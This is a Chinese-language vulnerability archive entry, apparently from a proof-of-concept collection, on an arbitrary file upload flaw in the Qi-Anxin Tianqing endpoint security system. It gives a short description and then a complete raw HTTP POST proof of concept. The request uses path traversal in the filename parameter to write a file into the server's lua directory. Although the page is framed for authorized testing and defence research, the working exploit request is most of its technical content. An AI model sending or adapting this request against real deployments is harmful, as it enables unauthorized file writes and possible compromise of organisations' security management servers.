---
title: 奇安信-天擎 client_upload_file文件上传漏洞
cve: ''
severity: 严重
type: 任意文件上传
vendor: 奇安信
product: 奇安信天擎
published: '2021-04-28'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2021-2435.html
biupoc_url: https://poc.biu.life/ti/R8KTo0o-17VcnXIhj4Pc30Rgc_331h7jtac6jltqGwFVj1pLGPfy8VDIwlUwkgr1uWEVLXqxO--bR4go1Y4SS4_2nyKA9dG8ZpSqqB4t3UI
references:
- https://www.ddpoc.com/DVB-2021-2435.html
---

# 奇安信-天擎 client_upload_file文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/R8KTo0o-17VcnXIhj4Pc30Rgc_331h7jtac6jltqGwFVj1pLGPfy8VDIwlUwkgr1uWEVLXqxO--bR4go1Y4SS4_2nyKA9dG8ZpSqqB4t3UI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件上传
- **影响产品**：奇安信天擎
- **收录日期**：2021-04-28
- **PoC 状态**：Public

## 描述

奇安信终端安全管理系统是面向政企单位推出的一体化终端安全产品解决方案。该产品集防病毒、终端安全管控、终端准入、终端审计、外设管控、EDR等功能于一体，兼容不同操作系统和计算平台，帮助客户实现平台一体化、功能一体化、数据一体化的终端安全立体防护。该设备存在文件上传漏洞，黑客可以获取系统敏感信息。

## PoC

```http
POST /api/client_upload_file.json?mid=202cb962ac59075b964b07152d234b10&md5=3cb95cfbe1035bce8c448fcaf80fe7d9&filename=../../lua/0CdA.LUAC HTTP/1.1
Host: 
Content-Type: multipart/form-data; boundary=----WebKitFormBoundaryLx7ATxHThfk91oxQ
Cookie: SKYLARe6721bd9ccd89f1a7ee7d79d35=71jm0o74c4k934fqechjeau0f7; YII_CSRF_TOKEN=74eae12048c53a096d8053873d9462ad07f1c51cs%3A40%3A%228a2d2746bb28b7bb46f038160b5e2c6d5b095d64%22%3B
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15

------WebKitFormBoundaryLx7ATxHThfk91oxQ
Content-Disposition: form-data; name="file"; filename="flash.php"
Content-Type: application/xxxx

hello,world
------WebKitFormBoundaryLx7ATxHThfk91oxQ--
```

独立文件：[`pocs/2021/2021_奇安信-天擎-client-upload-file文件上传漏洞.http`](../../pocs/2021/2021_奇安信-天擎-client-upload-file文件上传漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2021-2435.html
